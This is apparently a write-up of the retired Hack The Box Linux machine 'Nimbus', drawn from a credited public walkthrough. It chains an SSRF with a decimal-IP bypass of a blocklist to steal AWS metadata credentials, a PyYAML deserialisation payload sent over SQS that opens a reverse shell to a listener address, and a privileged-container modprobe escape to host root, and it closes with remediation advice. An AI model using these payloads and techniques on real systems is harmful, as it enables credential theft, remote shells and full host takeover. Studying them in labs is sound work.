# Nimbus — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Hard · Retired 14 Nov 2026

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's Nimbus walkthrough](https://0xdf.gitlab.io/2026/11/14/htb-nimbus.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace example IPs and the listener address with your own.

---

## Summary

Nimbus hosts a job-scheduler website backed by an emulated AWS environment (Floci, a LocalStack-style emulator). A server-side request forgery in the job-submission form, with a decimal-IP blocklist bypass, reaches the instance metadata service and steals AWS credentials. Those creds can write to an SQS queue, where a worker deserialises messages with unsafe PyYAML — RCE inside a container. The worker's own long-term keys talk directly to the Floci emulator (which doesn't enforce IAM), and a privileged CodeBuild container plus the kernel `modprobe` trick escapes to the host as root.

| Stage | Technique |
|---|---|
| Recon | SSRF → IMDS → steal `nimbus-web-role` creds |
| Foothold | `sqs:SendMessage` + PyYAML deserialisation → container shell |
| Pivot | Worker's long-term keys → direct Floci (root in emulator) |
| Root | Privileged CodeBuild container + modprobe escape → host root |

---

## Recon

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

SSH (22) and HTTP (80), redirecting to `nimbus.htb`. Subdomain fuzzing finds `aws.nimbus.htb`. The main site is a Python job scheduler that takes a YAML job or a URL to fetch YAML from. `aws.nimbus.htb` responds like an AWS endpoint — pointing the AWS CLI at it (`--endpoint-url`) confirms an emulated AWS.

## Recon → credentials via SSRF

The "fetch YAML from a URL" feature is an SSRF primitive. The filter is a simple substring blocklist (`169.254`, `127.0.0`, `localhost`, etc.), easy to bypass:

- Append a dummy `.yaml` parameter to beat the extension check.
- Use short or decimal IP forms: `127.1` = `127.0.0.1`; the IMDS address `169.254.169.254` in **decimal** avoids the `169.254` string.

Reaching the Instance Metadata Service (IMDSv1) leaks temporary credentials for `nimbus-web-role`:

```
http://<decimal-IMDS-IP>/latest/meta-data/iam/security-credentials/nimbus-web-role
```

Save them as an AWS profile (with region and `endpoint_url = http://aws.nimbus.htb`).

## Foothold — SQS + PyYAML deserialisation

The web role can't read much, but it *can* `sqs:send-message` to the `nimbus-jobs` queue. A worker pulls messages and parses them with unsafe `yaml.load`, so a PyYAML deserialisation payload runs code:

```bash
aws --profile nimbus sqs send-message \
  --queue-url http://floci:4566/<acct>/nimbus-jobs \
  --message-body '!!python/object/apply:os.system ["bash -c \"bash -i >& /dev/tcp/10.10.x.x/443 0>&1\"]"'
```

That returns a shell as `worker` inside a container; `user.txt` is in `/home/worker`.

## Pivot — direct access to Floci

The container's environment holds the worker's **long-term** AWS keys (`AKIA...`). Going through `aws.nimbus.htb` you're still the restricted `worker` role, but hitting the Floci emulator directly (`--endpoint-url http://floci:4566`) bypasses the nginx auth proxy — Floci doesn't enforce IAM, so you're effectively account root in the emulator.

## Root — privileged CodeBuild → host escape

Floci implements CodeBuild by running the build as a real Docker container on the host's daemon. Create a project with `privilegedMode: true`:

- The default image's entrypoint exits immediately as root, so the build container dies before your commands run. Keep it alive by smuggling a bash exported function via a `BASH_FUNC_name%%` environment variable (`export -f`), which overrides the entrypoint command.
- In the build, find the overlay upper-dir (the host path of the container's `/`), write a helper script there, point `/proc/sys/kernel/modprobe` at it, then trigger module loading by executing a file with an unknown format. The kernel runs the helper **as root in the host namespace**.

Have the helper drop your SSH key into root's `authorized_keys`, then SSH in as root for `root.txt`. (This is the same idea as the classic cgroups `release_agent` escape, via a different kernel hook.)

## How to fix it

- Validate SSRF targets with an allowlist of resolved IPs, not a string blocklist, and enforce IMDSv2.
- Parse untrusted YAML with `yaml.safe_load`, never `yaml.load` with the full loader.
- Don't expose the cloud emulator's internal port without IAM enforcement, and don't hand out long-term keys to workers.
- Never allow privileged CodeBuild containers on a shared host daemon.
